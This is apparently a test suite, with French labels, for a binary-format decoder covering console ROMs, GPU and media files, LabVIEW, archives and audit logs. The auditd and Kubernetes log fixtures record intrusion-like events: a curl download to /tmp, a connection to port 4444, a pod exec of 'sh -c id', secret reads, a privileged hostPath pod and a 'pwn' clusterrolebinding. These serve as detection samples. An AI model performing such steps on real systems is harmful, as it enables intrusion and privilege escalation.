// Formats de 2.4 (parité REA 7) : cartouches Mega Drive (dont copies SMD), Nintendo 64 (trois ordres, CIC, CRC),
// Nintendo DS (FNT, FAT, recouvrements), ressources GPU et médias (DDS, GLB, KTX, KTX2, Bink, cache Vulkan, XMA2, Opus),
// conteneurs LabVIEW, archives ar minces, paquets Unity, journaux d'audit auditd et Kubernetes. Fixtures construites
// d'après les spécifications publiques ; aucune donnée propriétaire.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { deflateSync } from 'node:zlib';
import { call, data, put, cat, u16, u32, u64, u16b, u32b, tar, elf32 } from './helpers.ts';
import { identify } from '../src/formats/identify.ts';
import { crc16Modbus } from '../src/formats/roms.ts';

// ---------- Mega Drive ----------
function mdImage(): Buffer {
  const m = Buffer.alloc(0x4000);
  m.writeUInt32BE(0x00fffe00, 0); m.writeUInt32BE(0x00000200, 4);
  for (let i = 2; i < 64; i++) m.writeUInt32BE(0x00000300, i * 4);
  m.write('SEGA MEGA DRIVE ', 0x100, 'latin1'); m.write('(C)REVX 2026.DEC', 0x110, 'latin1');
  m.write('REVELIX'.padEnd(48), 0x120, 'latin1'); m.write('REVELIX TEST'.padEnd(48), 0x150, 'latin1');
  m.write('GM 00001234-', 0x180, 'latin1'); m.write('01', 0x18c, 'latin1'); m.write('J6'.padEnd(16), 0x190, 'latin1');
  m.writeUInt32BE(0, 0x1a0); m.writeUInt32BE(0x3fff, 0x1a4); m.writeUInt32BE(0xff0000, 0x1a8); m.writeUInt32BE(0xffffff, 0x1ac);
  m.write('RA', 0x1b0, 'latin1'); m[0x1b2] = 0xf8; m[0x1b3] = 0x20; m.writeUInt32BE(0x200001, 0x1b4); m.writeUInt32BE(0x203fff, 0x1b8);
  m.write(' '.repeat(52), 0x1bc, 'latin1'); m.write('JUE', 0x1f0, 'latin1'); m.write(' '.repeat(13), 0x1f3, 'latin1');
  for (let i = 0x200; i < 0x4000; i++) m[i] = (i * 7) & 0xff;
  let s = 0; for (let o = 0x200; o < 0x4000; o += 2) s = (s + m.readUInt16BE(o)) & 0xffff;
  m.writeUInt16BE(s, 0x18e);
  return m;
}
function smd(m: Buffer): Buffer {
  const n = m.length / 16384, h = Buffer.alloc(512); h[0] = n; h[1] = 3; h[8] = 0xaa; h[9] = 0xbb;
  const blocks = Array.from({ length: n }, (_, k) => { const b = Buffer.alloc(16384); for (let i = 0; i < 8192; i++) { b[i] = m[k * 16384 + 2 * i + 1]; b[8192 + i] = m[k * 16384 + 2 * i]; } return b; });
  return Buffer.concat([h, ...blocks]);
}
test('Mega Drive : en-tête, vecteurs, somme recalculée, région et périphériques ; copie SMD remise à plat', async () => {
  const img = mdImage(), f = put('md/rom.bin', img), r = await data('decode', { target: f });
  assert.equal(r.genre, 'Mega Drive'); assert.equal(r.disposition, 'image linéaire');
  assert.equal(r.somme.accord, true); assert.deepEqual(r.anomalies, []);
  assert.deepEqual(r.region, { style: 'lettres', regions: ['Japon', 'Amériques', 'Europe'] });
  assert.deepEqual(r.peripheriques, ['manette', 'manette 6 boutons']);
  assert.equal(r.ram_externe.type, 'sauvegardée par pile, 8 bits (adresses impaires)');
  assert.equal(r.ram.nature, 'RAM de travail'); assert.equal(r.reset_pc, '0x200');
  assert.equal(r.vecteurs[30].nom, 'IRQ 6 (balayage vertical)'); assert.equal(r.numero_serie, 'GM 00001234-'); assert.equal(r.revision, '01');
  // Copie SMD : reconnue par sa structure, désentrelacée, mêmes faits
  const s = smd(img), fs = put('md/rom.smd', s);
  assert.equal(identify(s, 'x.bin').type, 'md');
  const rs = await data('decode', { target: fs });
  assert.match(rs.disposition, /SMD/); assert.equal(rs.somme.accord, true); assert.equal(rs.blocs_smd, 1);
  const prog = await data('unpack', { target: fs, action: 'list' });
  assert.deepEqual(prog.map((e: any) => e.chemin), ['vecteurs.bin', 'entete.bin', 'programme.bin']);
  // Somme fausse et vecteur Reset hors de la ROM : dits
  const bad = Buffer.from(img); bad[0x300] ^= 0xff; bad.writeUInt32BE(0x00400000, 4);
  const rb = await data('decode', { target: put('md/bad.bin', bad) });
  assert.ok(rb.anomalies.some((a: string) => /somme de contrôle déclarée/.test(a)));
  assert.ok(rb.anomalies.some((a: string) => /Reset 0x400000 hors de la plage ROM/.test(a)));
});

// ---------- Nintendo 64 ----------
const CRC32 = Array.from({ length: 256 }, (_, n) => { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? (c >>> 1) ^ 0xedb88320 : c >>> 1; return c >>> 0; });
/** Quatre derniers octets choisis pour que le CRC32 de la zone vaille « want » (inversion de la table). */
function forgeCrc(d: Buffer, want: number): void {
  const rev = new Map(CRC32.map((v, i) => [v >>> 24, i]));
  let s = (want ^ 0xffffffff) >>> 0;
  const idx: number[] = [];
  for (let k = 3; k >= 0; k--) { const i = rev.get(s >>> 24)!; idx[k] = i; s = ((s ^ CRC32[i]) << 8) >>> 0; }
  let st = 0xffffffff;
  for (let i = 0; i < d.length - 4; i++) st = (CRC32[(st ^ d[i]) & 255] ^ (st >>> 8)) >>> 0;
  for (let k = 0; k < 4; k++) { const b = (st ^ idx[k]) & 255; d[d.length - 4 + k] = b; st = (CRC32[idx[k]] ^ (st >>> 8)) >>> 0; }
}
/** Paire de CRC N64 (n64crc.c, CIC 6102) écrite indépendamment de l'outil, en BigInt. */
function n64crc6102(d: Buffer): [number, number] {
  const M = 0xffffffffn, seed = 0xf8ca4ddcn;
  let t1 = seed, t2 = seed, t3 = seed, t4 = seed, t5 = seed, t6 = seed;
  for (let i = 0x1000; i < 0x101000; i += 4) {
    const w = BigInt(i + 4 <= d.length ? d.readUInt32BE(i) : 0), sh = w & 31n, r = ((w << sh) | (w >> (32n - sh))) & M;
    if (((t6 + w) & M) < t6) t4 = (t4 + 1n) & M;
    t6 = (t6 + w) & M; t3 ^= w; t5 = (t5 + r) & M; t2 = t2 > w ? t2 ^ r : t2 ^ t6 ^ w; t1 = (t1 + (t5 ^ w)) & M;
  }
  return [Number(t6 ^ t4 ^ t3), Number(t5 ^ t2 ^ t1)];
}
test('Nintendo 64 : CIC reconnue par son IPL3, paire de CRC recalculée, ordres z64/v64/n64 remis en gros-boutiste', async () => {
  const z = Buffer.alloc(0x101000);
  z.writeUInt32BE(0x80371240, 0); z.writeUInt32BE(0xf, 4); z.writeUInt32BE(0x80000400, 8); z.writeUInt32BE(0x0000144b, 12);
  z.write('REVELIX TEST'.padEnd(20), 0x20, 'latin1'); z.write('N', 0x3b, 'latin1'); z.write('RX', 0x3c, 'latin1'); z.write('E', 0x3e, 'latin1');
  for (let i = 0x40; i < 0x1000; i++) z[i] = (i * 13) & 0xff;
  forgeCrc(z.subarray(0x40, 0x1000), 0x90bb6cb5);
  for (let i = 0x1000; i < z.length; i++) z[i] = (i * 31 + (i >> 8)) & 0xff;
  const [c1, c2] = n64crc6102(z); z.writeUInt32BE(c1, 0x10); z.writeUInt32BE(c2, 0x14);
  const r = await data('decode', { target: put('n64/t.z64', z) });
  assert.equal(r.cic, '6102/7101'); assert.equal(r.ipl3_crc32, '0x90bb6cb5'); assert.equal(r.crc.etat, 'accord');
  assert.equal(r.titre, 'REVELIX TEST'); assert.equal(r.support, 'cartouche'); assert.equal(r.code_jeu, 'RX'); assert.equal(r.destination.nom, 'Amérique du Nord');
  assert.equal(r.libultra.lecture, '2.0K (convention n64brew)'); assert.deepEqual(r.anomalies, []);
  // v64 (paires échangées) et n64 (mots inversés) : mêmes faits, programme.z64 identique au fichier z64
  const v = Buffer.from(z); for (let i = 0; i < v.length; i += 2) { const t = v[i]; v[i] = v[i + 1]; v[i + 1] = t; }
  const n = Buffer.from(z); for (let i = 0; i < n.length; i += 4) n.subarray(i, i + 4).reverse();
  for (const [name, b, order] of [['t.v64', v, 'v64'], ['t.n64', n, 'n64']] as const) {
    const f = put(`n64/${name}`, b), q = await data('decode', { target: f });
    assert.equal(q.ordre_source, order); assert.equal(q.crc.etat, 'accord');
    const p = await call('unpack', { target: f, action: 'read', path: 'programme.z64', max_bytes: 4 });
    assert.match(p.text, /80 37 12 40|80371240/);
  }
  // Un octet changé dans la fenêtre : désaccord dit avec les deux paires
  const bad = Buffer.from(z); bad[0x2000] ^= 1;
  const rb = await data('decode', { target: put('n64/bad.z64', bad) });
  assert.equal(rb.crc.etat, 'désaccord'); assert.ok(rb.anomalies.some((a: string) => /paire de CRC déclarée/.test(a)));
  // IPL3 inconnu : CRC non vérifiée, dit
  const u = Buffer.from(z); u[0x100] ^= 0xff;
  const ru = await data('decode', { target: put('n64/unk.z64', u) });
  assert.equal(ru.cic, 'inconnue'); assert.equal(ru.crc.etat, 'non vérifiée');
});

// ---------- Nintendo DS ----------
function ndsRom(): Buffer {
  const b = Buffer.alloc(0x700);
  b.write('REVELIX', 0, 'latin1'); b.write('RVLX', 0x0c, 'latin1'); b.write('01', 0x10, 'latin1'); b[0x14] = 1;
  b.writeUInt32LE(0x200, 0x20); b.writeUInt32LE(0x02000000, 0x24); b.writeUInt32LE(0x02000000, 0x28); b.writeUInt32LE(0x100, 0x2c);
  b.writeUInt32LE(0x300, 0x30); b.writeUInt32LE(0x037f8000, 0x34); b.writeUInt32LE(0x037f8000, 0x38); b.writeUInt32LE(0x100, 0x3c);
  // FNT : table principale (racine, sous-répertoire), puis sous-tables
  const fnt = 0x400, root = cat([5], 'a.txt', [0x83], 'sub', u16(0xf001), [0]), sub = cat([5], 'b.bin', [0]);
  const main = cat(u32(16), u16(0), u16(2), u32(16 + root.length), u16(1), u16(0xf000));
  cat(main, root, sub).copy(b, fnt);
  b.writeUInt32LE(fnt, 0x40); b.writeUInt32LE(16 + root.length + sub.length, 0x44);
  // FAT : trois fichiers, le troisième pris par un recouvrement ARM9
  const fat = 0x500; [[0x600, 0x610], [0x610, 0x620], [0x620, 0x630]].forEach(([s, e], i) => { b.writeUInt32LE(s, fat + i * 8); b.writeUInt32LE(e, fat + i * 8 + 4); });
  b.writeUInt32LE(fat, 0x48); b.writeUInt32LE(24, 0x4c);
  cat(u32(0), u32(0x02100000), u32(0x10), u32(0), u32(0), u32(0), u32(2), u32(0)).copy(b, 0x580);
  b.writeUInt32LE(0x580, 0x50); b.writeUInt32LE(32, 0x54);
  b.write('fichier A', 0x600, 'latin1'); b.write('fichier B', 0x610, 'latin1');
  b.writeUInt32LE(0x700, 0x80); b.writeUInt32LE(0x200, 0x84);
  b.writeUInt16LE(crc16Modbus(b.subarray(0xc0, 0x15c)), 0x15c);
  b.writeUInt16LE(crc16Modbus(b.subarray(0, 0x15e)), 0x15e);
  return b;
}
test('Nintendo DS : en-tête et CRC, binaires, recouvrements, arbre FNT ; une ROM GBA n’est plus prise pour une DS', async () => {
  const b = ndsRom();
  assert.equal(identify(b, 'x.nds').type, 'nds');
  const r = await data('decode', { target: put('nds/t.nds', b) });
  assert.equal(r.titre, 'REVELIX'); assert.equal(r.code_jeu, 'RVLX'); assert.equal(r.unite, 'Nintendo DS');
  assert.equal(r.crc_entete.declare, r.crc_entete.calcule); assert.equal(r.fichiers_fat, 3); assert.equal(r.repertoires, 2); assert.equal(r.recouvrements.arm9, 1);
  assert.ok(r.anomalies.some((a: string) => /pas de logo Nintendo/.test(a)));
  const paths = r.contenu.map((x: any) => x.chemin);
  for (const p of ['arm9.bin', 'arm7.bin', 'fichiers/a.txt', 'fichiers/sub/b.bin', 'recouvrements/arm9/recouvrement_0.bin', 'entete.bin']) assert.ok(paths.includes(p), p);
  const t = await call('unpack', { target: put('nds/t2.nds', b), action: 'read', path: 'fichiers/sub/b.bin' });
  assert.match(t.text, /fichier B/);
  // GBA : le logo commence à l'octet 4 ; ce n'est pas une DS
  const gba = Buffer.alloc(0x200); Buffer.from('24ffae51699aa221', 'hex').copy(gba, 4); gba[0xb2] = 0x96;
  assert.equal(identify(gba, 'x.gba').type, 'gba');
});

// ---------- Ressources GPU et médias ----------
test('DDS DX10 (BC7, niveaux) et GLB (bloc JSON, BIN, image interne, image externe) : faits et régions', async () => {
  const h = Buffer.alloc(148); h.write('DDS ', 0, 'latin1'); h.writeUInt32LE(124, 4); h.writeUInt32LE(0x1 | 0x2 | 0x4 | 0x1000 | 0x20000, 8); h.writeUInt32LE(16, 12); h.writeUInt32LE(16, 16); h.writeUInt32LE(3, 28);
  h.writeUInt32LE(32, 76); h.writeUInt32LE(4, 80); h.write('DX10', 84, 'latin1'); h.writeUInt32LE(0x401008, 108);
  h.writeUInt32LE(98, 128); h.writeUInt32LE(3, 132); h.writeUInt32LE(0, 136); h.writeUInt32LE(1, 140);
  const want = (4 * 4 + 2 * 2 + 1) * 16; // 16×16, 8×8, 4×4 en blocs BC7 de 16 octets
  const r = await data('decode', { target: put('gpu/t.dds', cat(h, Buffer.alloc(want))) });
  assert.equal(r.dx10.format, 'BC7_UNORM'); assert.equal(r.octets_attendus, want); assert.equal(r.accord, 'cohérent');
  const tr = await data('decode', { target: put('gpu/short.dds', cat(h, Buffer.alloc(want - 16))) });
  assert.equal(tr.accord, 'tronqué');
  // GLB : JSON (aligné sur 4 par des espaces), BIN avec une image PNG de 8 octets, une image externe
  const png = Buffer.from('89504e470d0a1a0a', 'hex');
  const j = JSON.stringify({ asset: { version: '2.0', generator: 'essai' }, buffers: [{ byteLength: 8 }], bufferViews: [{ buffer: 0, byteOffset: 0, byteLength: 8 }], images: [{ bufferView: 0, mimeType: 'image/png' }, { uri: 'tex.jpg' }], meshes: [{}, {}] });
  const jb = Buffer.from(j.padEnd(Math.ceil(j.length / 4) * 4, ' ')), glb = cat('glTF', u32(2), u32(12 + 8 + jb.length + 8 + 8), u32(jb.length), u32(0x4e4f534a), jb, u32(8), u32(0x004e4942), png);
  const g = await data('decode', { target: put('gpu/t.glb', glb) });
  assert.equal(g.nombres.meshes, 2); assert.equal(g.images_externes, 1); assert.equal(g.accord, 'cohérent');
  assert.deepEqual(g.regions.map((x: any) => x.chemin), ['scene.json', 'binaire.bin', 'images/0.png']);
  const img = await call('unpack', { target: put('gpu/t2.glb', glb), action: 'read', path: 'images/0.png' });
  assert.match(img.text, /PNG/);
});
test('KTX 1.1 (clés, niveaux) et KTX2 (DFD, KVD, index des niveaux) ; KTX2 enfin reconnu', async () => {
  const kv = cat(u32(17), 'KTXorientation\0rd', [0, 0, 0]);
  const k1 = cat(Buffer.from('ab4b5458203131bb0d0a1a0a', 'hex'), u32(0x04030201), u32(0x1401), u32(1), u32(0x1908), u32(0x8058), u32(0x1908), u32(4), u32(4), u32(0), u32(0), u32(1), u32(2), u32(kv.length), kv, u32(64), Buffer.alloc(64), u32(16), Buffer.alloc(16));
  const r1 = await data('decode', { target: put('gpu/t.ktx', k1) });
  assert.equal(r1.format, 'KTX 1.1'); assert.equal(r1.cles.KTXorientation, 'rd'); assert.deepEqual(r1.regions.map((x: any) => x.taille), [kv.length, 64, 16]); assert.equal(r1.accord, 'cohérent');
  const kvd = cat(u32(18), 'KTXwriter\0revelix', [0], [0, 0]), dfd = Buffer.alloc(44), lvl = Buffer.alloc(32);
  const base = 80 + 24, k2 = cat(Buffer.from('ab4b5458203230bb0d0a1a0a', 'hex'), u32(37), u32(1), u32(4), u32(4), u32(0), u32(0), u32(1), u32(1), u32(0), u32(base), u32(44), u32(base + 44), u32(kvd.length), u64(0), u64(0), u64(base + 44 + kvd.length), u64(32), u64(32), dfd, kvd, lvl);
  assert.equal(identify(k2, 'x.ktx2').desc, 'Texture KTX2');
  const r2 = await data('decode', { target: put('gpu/t.ktx2', k2) });
  assert.equal(r2.vkFormat, 'R8G8B8A8_UNORM (37)'); assert.equal(r2.cles.KTXwriter, 'revelix'); assert.equal(r2.accord, 'cohérent');
  assert.deepEqual(r2.regions.map((x: any) => x.chemin), ['dfd.bin', 'kvd.bin', 'niveaux/0.bin']);
});
test('Bink 2 (piste audio, table des images) et cache de pipelines Vulkan', async () => {
  const frames = [0x100 | 1, 0x180, 0x200];
  const head = cat('KB2g', u32(0), u32(2), u32(0x80), u32(2), u32(640), u32(360), u32(30), u32(1), u32(0), u32(1), u32(0x1000), u16(48000), u16(0x6000), u32(7), ...frames.map((x) => u32(x)));
  const bk = Buffer.concat([head, Buffer.alloc(0x200 - head.length)]); bk.writeUInt32LE(bk.length - 8, 4);
  const r = await data('decode', { target: put('media/t.bk2', bk) });
  assert.equal(r.format, 'Bink 2'); assert.equal(r.images, 2); assert.equal(r.audio[0].frequence, 48000); assert.equal(r.audio[0].canaux, 2); assert.equal(r.audio[0].piste, 7);
  assert.equal(r.images_cles, 1); assert.equal(r.accord, 'cohérent'); assert.deepEqual(r.regions.map((x: any) => x.chemin), ['positions_images.bin', 'images.bin']);
  const vk = cat(u32(32), u32(1), u32(0x10de), u32(0x2684), Buffer.from('00112233445566778899aabbccddeeff', 'hex'), Buffer.alloc(64, 7));
  assert.equal(identify(vk, 'cache.bin').type, 'vkcache');
  const v = await data('decode', { target: put('gpu/pipeline.cache', vk) });
  assert.equal(v.fabricant, 'NVIDIA (0x10de)'); assert.equal(v.uuid, '00112233-4455-6677-8899-aabbccddeeff'); assert.equal(v.donnees_du_pilote, 64);
});
test('RIFF XMA2 (XMA2WAVEFORMATEX) et Ogg Opus (table de canaux, pré-saut, gain)', async () => {
  const fmt = cat(u16(0x166), u16(2), u32(48000), u32(0), u16(2048), u16(16), u16(34), u16(1), u32(3), u32(96000), u32(2048), u32(0), u32(96000), u32(0), u32(0), [0, 4], u16(1));
  const wav = cat('RIFF', u32(4 + 8 + fmt.length + 8 + 2048 + 8 + 4), 'WAVE', 'fmt ', u32(fmt.length), fmt, 'data', u32(2048), Buffer.alloc(2048), 'seek', u32(4), u32b(2048));
  const r = await data('decode', { target: put('media/t.xma', wav) });
  assert.equal(r.codec, 'XMA2'); assert.equal(r.xma2.echantillons_encodes, 96000); assert.equal(r.xma2.blocs, 1); assert.equal(r.xma2.entrees_seek, 1);
  const parts = await data('unpack', { target: put('media/t2.xma', wav), action: 'list' });
  assert.deepEqual(parts.map((e: any) => e.chemin), ['blocs/00_fmt.bin', 'blocs/01_data.bin', 'blocs/02_seek.bin']);
  const head = cat('OpusHead', [1, 3], u16(312), u32(48000), u16(0x0100), [1, 2, 1, 0, 1, 2]);
  const page = (serial: number, seq: number, flag: number, body: Buffer) => cat('OggS', [0, flag], u64(0), u32(serial), u32(seq), u32(0), [1, body.length], body);
  const tags = cat('OpusTags', u32(7), 'revelix', u32(0));
  const o = await data('decode', { target: put('media/t.opus', cat(page(9, 0, 2, head), page(9, 1, 0, tags))) });
  const s = o.flux[0];
  assert.equal(s.codec, 'Opus'); assert.equal(s.canaux, 3); assert.equal(s.pre_saut, 312); assert.equal(s.gain_sortie_db, 1); assert.equal(s.famille_canaux, 1);
  assert.deepEqual(s.table_canaux, { flux: 2, flux_couples: 1, correspondance: [0, 1, 2] });
});

// ---------- LabVIEW ----------
/** Conteneur RSRC minimal : blocs « vers » (version 20.0) et « BDHb » (zlib), un nom de section. */
function rsrcFile(): Buffer {
  const vers = cat(u32b(0x20008000), u16b(0), [4], '20.0', [0]), heap = Buffer.from('diagramme'), z = cat(u32b(heap.length), deflateSync(heap));
  const sec = (d: Buffer) => cat(u32b(d.length), d), data0 = cat(sec(vers), sec(z)), dataOff = 32;
  const blocks = [['vers', 0], ['BDHb', vers.length + 4]] as const, binfoOff = 52, nBlocks = blocks.length;
  const descOff = 4 + nBlocks * 12;
  const binfo = cat(u32b(nBlocks - 1), ...blocks.map(([id], i) => cat(id, u32b(0), u32b(descOff + i * 20))), ...blocks.map(([id, off]) => cat(u32b(0), u32b(id === 'vers' ? 0 : 0xffffffff), u32b(0), u32b(off), u32b(0))));
  const infoOff = dataOff + data0.length, binfoSize = binfoOff + binfo.length, names = cat([8], 'essai.vi');
  const header = (n: number) => cat('RSRC\r\n', u16b(3), 'LVIN', 'LBVW', u32b(infoOff), u32b(n), u32b(dataOff), u32b(data0.length));
  const info = cat(header(binfoSize + names.length), u32b(0), u32b(0), u32b(0x20), u32b(binfoOff), u32b(binfoSize), binfo, names);
  return cat(header(binfoSize + names.length), data0, info);
}
test('LabVIEW : en-tête RSRC, version du bloc vers, sections zlib décodées, tas, noms ; sections extraites', async () => {
  const b = rsrcFile();
  assert.equal(identify(b, 'x.vi').type, 'labview');
  const r = await data('decode', { target: put('lv/essai.vi', b) });
  assert.equal(r.version_labview, '20.0'); assert.equal(r.version_lue, 'observée'); assert.equal(r.texte_version, '20.0');
  assert.equal(r.tas_diagramme, 'présent'); assert.equal(r.tas_face_avant, 'absent');
  const bdh = r.sections.find((s: any) => s.bloc === 'BDHb');
  assert.equal(bdh.codage, 'zlib'); assert.equal(bdh.taille_decodee, 9); assert.equal(r.sections.find((s: any) => s.bloc === 'vers').nom, 'essai.vi');
  const t = await call('unpack', { target: put('lv/essai2.vi', b), action: 'read', path: 'BDHb/0.bin' });
  assert.match(t.text, /diagramme/);
});

// ---------- Archives ----------
test('ar : archive mince GNU (membres extérieurs jamais ouverts), noms longs Microsoft, tables de symboles comptées', async () => {
  const hdr = (name: string, size: number) => Buffer.from(`${name.padEnd(16)}${'0'.padEnd(12)}${'0'.padEnd(6)}${'0'.padEnd(6)}${'100644'.padEnd(8)}${String(size).padEnd(10)}\`\n`, 'latin1');
  const names = Buffer.from('dossier/tres_long_nom_objet.o/\n');
  const thin = cat('!<thin>\n', hdr('/', 4), u32b(0), hdr('//', names.length), names, [0x0a], hdr('/0', 1234), hdr('court.o/', 99));
  const l = await data('unpack', { target: put('ar/thin.a', thin), action: 'list' });
  assert.deepEqual(l.map((e: any) => [e.chemin, e.taille]), [['dossier/tres_long_nom_objet.o', 1234], ['court.o', 99]]);
  assert.ok(l.every((e: any) => /fichier extérieur/.test(e.methode)));
  const o = await call('unpack', { target: put('ar/thin2.a', thin), action: 'list' });
  assert.ok(o.limits.some((x: string) => /archive mince GNU : 2 membre/.test(x)) && o.limits.some((x: string) => /1 table\(s\) de symboles/.test(x)));
  await assert.rejects(call('unpack', { target: put('ar/thin3.a', thin), action: 'read', path: 'court.o' }), /fichier extérieur/);
  // Microsoft : table « // » de chaînes terminées par NUL
  const ms = Buffer.from('un_nom_tres_long.obj\0autre_nom_long.obj\0');
  const lib = cat('!<arch>\n', hdr('/', 4), u32b(0), hdr('/', 4), u32(0), hdr('//', ms.length), ms, hdr('/0', 2), 'AB', hdr('/21', 2), 'CD');
  const m = await data('unpack', { target: put('ar/ms.lib', lib), action: 'list' });
  assert.deepEqual(m.map((e: any) => e.chemin), ['un_nom_tres_long.obj', 'autre_nom_long.obj']);
});
test('tar : paquet Unity (.unitypackage) renommé d’après ses fichiers pathname', async () => {
  const g1 = '0123456789abcdef0123456789abcdef', g2 = 'fedcba9876543210fedcba9876543210';
  const t = tar({ [`${g1}/asset`]: 'contenu de la scène', [`${g1}/asset.meta`]: 'guid: 1', [`${g1}/pathname`]: 'Assets/Scenes/Main.unity\n00', [`${g2}/pathname`]: 'Assets/Scripts', [`${g2}/asset.meta`]: 'folderAsset: yes' });
  const o = await call('unpack', { target: put('unity/p.tar', t), action: 'list' });
  const paths = o.data.map((e: any) => e.chemin);
  for (const p of ['Assets/Scenes/Main.unity', 'Assets/Scenes/Main.unity.meta', 'Assets/Scripts.meta', `${g1}/pathname`]) assert.ok(paths.includes(p), p);
  assert.ok(o.limits.some((x: string) => /paquet Unity : 2 ressource\(s\) nommée\(s\), 3 entrée\(s\) renommées/.test(x)));
});

// ---------- Journaux d'audit ----------
test('auditd : événements regroupés, commandes (arguments hexadécimaux), réseau, échecs, appels sensibles, SELinux', async () => {
  const L = [
    'type=SYSCALL msg=audit(1764590000.100:10): arch=c000003e syscall=59 success=yes exit=0 a0=1 items=1 ppid=1 pid=200 auid=1000 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts0 ses=3 comm="curl" exe="/usr/bin/curl" key="exec"',
    'type=EXECVE msg=audit(1764590000.100:10): argc=3 a0="curl" a1="-o" a2=2F746D702F6D6F6E206669636869657220',
    'type=CWD msg=audit(1764590000.100:10): cwd="/root"',
    'type=SYSCALL msg=audit(1764590001.000:11): arch=c000003e syscall=42 success=no exit=-111 a0=3 items=0 ppid=200 pid=201 auid=1000 uid=0 euid=0 comm="curl" exe="/usr/bin/curl"',
    'type=SOCKADDR msg=audit(1764590001.000:11): saddr=0200115C0A0000050000000000000000',
    'type=SYSCALL msg=audit(1764590002.000:12): arch=c000003e syscall=101 success=yes exit=0 auid=1000 uid=1000 euid=1000 comm="gdb" exe="/usr/bin/gdb"',
    "type=USER_LOGIN msg=audit(1764590003.000:13): pid=300 uid=0 auid=4294967295 ses=4294967295 msg='op=login acct=\"admin\" exe=\"/usr/sbin/sshd\" hostname=? addr=203.0.113.9 terminal=ssh res=failed'",
    'type=AVC msg=audit(1764590004.000:14): avc:  denied  { write } for  pid=400 comm="nginx" name="html" scontext=system_u:system_r:httpd_t:s0 tcontext=unconfined_u:object_r:user_home_t:s0 tclass=dir permissive=0',
    'type=DAEMON_START msg=audit(1764589999.000:9) op=start ver=3.1 format=enriched res=success',
    'type=UNKNOWN[1329] msg=?',
  ];
  const r = await data('decode', { target: put('logs/audit.log', L.join('\n') + '\n') });
  assert.equal(r.evenements, 6); assert.equal(r.enregistrements_sans_horodatage, 1);
  assert.equal(r.commandes[0].commande, 'curl -o /tmp/mon fichier '); assert.equal(r.commandes[0].repertoire, '/root'); assert.equal(r.commandes[0].utilisateur, '1000');
  assert.equal(r.reseau[0].adresse, '10.0.0.5:4444'); assert.equal(r.reseau[0].appel, 'connect');
  assert.equal(r.appels_echoues.total, 1); assert.equal(r.appels_sensibles[0].appel, 'ptrace');
  assert.equal(r.authentifications.echouees, 1); assert.deepEqual(r.authentifications.echecs_par_adresse, { '203.0.113.9': 1 });
  assert.equal(r.selinux[0].decision, 'refusé'); assert.equal(r.selinux[0].permissions, 'write');
  assert.equal(r.elevations[0].exe, '/usr/bin/curl'); assert.deepEqual(r.cles_de_regles, { exec: 1 });
});
test('Kubernetes : étapes d’une requête comptées une fois, exec dans un pod, secrets, anonymes, pod privilégié, RBAC, AKS et GKE', async () => {
  const ev = (o: any) => JSON.stringify({ kind: 'Event', apiVersion: 'audit.k8s.io/v1', level: 'RequestResponse', ...o });
  const lines = [
    ev({ auditID: 'a1', stage: 'RequestReceived', verb: 'create', requestURI: '/api/v1/namespaces/prod/pods/web/exec?command=sh&command=-c&command=id&container=app', user: { username: 'alice' }, sourceIPs: ['198.51.100.7'], objectRef: { resource: 'pods', namespace: 'prod', name: 'web', subresource: 'exec' }, requestReceivedTimestamp: '2026-12-01T10:00:00Z' }),
    ev({ auditID: 'a1', stage: 'ResponseComplete', verb: 'create', requestURI: '/api/v1/namespaces/prod/pods/web/exec?command=sh&command=-c&command=id&container=app', user: { username: 'alice' }, sourceIPs: ['198.51.100.7'], objectRef: { resource: 'pods', namespace: 'prod', name: 'web', subresource: 'exec' }, responseStatus: { code: 101 }, stageTimestamp: '2026-12-01T10:00:01Z' }),
    ev({ auditID: 'a2', stage: 'ResponseComplete', verb: 'get', requestURI: '/api/v1/namespaces/prod/secrets/db', user: { username: 'alice' }, objectRef: { resource: 'secrets', namespace: 'prod', name: 'db' }, responseStatus: { code: 200 }, stageTimestamp: '2026-12-01T10:01:00Z' }),
    ev({ auditID: 'a3', stage: 'ResponseComplete', verb: 'list', requestURI: '/api/v1/secrets', user: { username: 'system:anonymous', groups: ['system:unauthenticated'] }, responseStatus: { code: 403 }, annotations: { 'authorization.k8s.io/decision': 'forbid' }, stageTimestamp: '2026-12-01T10:02:00Z' }),
    ev({ auditID: 'a4', stage: 'ResponseComplete', verb: 'create', requestURI: '/api/v1/namespaces/prod/pods', user: { username: 'bob' }, objectRef: { resource: 'pods', namespace: 'prod', name: 'x' }, requestObject: { spec: { hostPID: true, containers: [{ name: 'c', securityContext: { privileged: true } }], volumes: [{ hostPath: { path: '/' } }] } }, responseStatus: { code: 201 }, stageTimestamp: '2026-12-01T10:03:00Z' }),
    ev({ auditID: 'a5', stage: 'ResponseComplete', verb: 'create', requestURI: '/apis/rbac.authorization.k8s.io/v1/clusterrolebindings', user: { username: 'bob' }, objectRef: { resource: 'clusterrolebindings', name: 'pwn', apiGroup: 'rbac.authorization.k8s.io' }, responseStatus: { code: 201 }, stageTimestamp: '2026-12-01T10:04:00Z' }),
    JSON.stringify({ category: 'kube-audit', properties: { log: ev({ auditID: 'a6', stage: 'ResponseComplete', verb: 'get', requestURI: '/api/v1/nodes', user: { username: 'aks' }, objectRef: { resource: 'nodes' }, responseStatus: { code: 200 } }) } }),
    JSON.stringify({ protoPayload: { '@type': 'type.googleapis.com/google.cloud.audit.AuditLog', serviceName: 'k8s.io', methodName: 'io.k8s.core.v1.pods.delete', resourceName: 'core/v1/namespaces/prod/pods/web', authenticationInfo: { principalEmail: 'carol@example.test' }, requestMetadata: { callerIp: '192.0.2.4' }, status: { code: 7 } }, insertId: 'g1', timestamp: '2026-12-01T10:05:00Z' }),
  ];
  const r = await data('decode', { target: put('logs/k8s-audit.log', lines.join('\n')) });
  assert.equal(r.enregistrements, 8); assert.equal(r.requetes, 7); assert.equal(r.etapes_regroupees, 1);
  assert.deepEqual(r.sources, { natif: 6, AKS: 1, GKE: 1 });
  assert.equal(r.executions_dans_les_pods[0].commande, 'sh -c id'); assert.equal(r.executions_dans_les_pods[0].conteneur, 'app');
  assert.equal(r.acces_aux_secrets.length, 2); assert.equal(r.acces_anonymes.length, 1);
  assert.deepEqual(r.pods_privilegies[0].raisons, ['hostPID', 'c privilégié', 'hostPath /']);
  assert.equal(r.changements_rbac[0].objet, 'clusterrolebindings pwn');
  assert.ok(r.refus.some((x: any) => x.utilisateur === 'carol@example.test' && x.code === 403));
});

// ---------- DWARF : unité squelette d'un DWARF séparé ----------
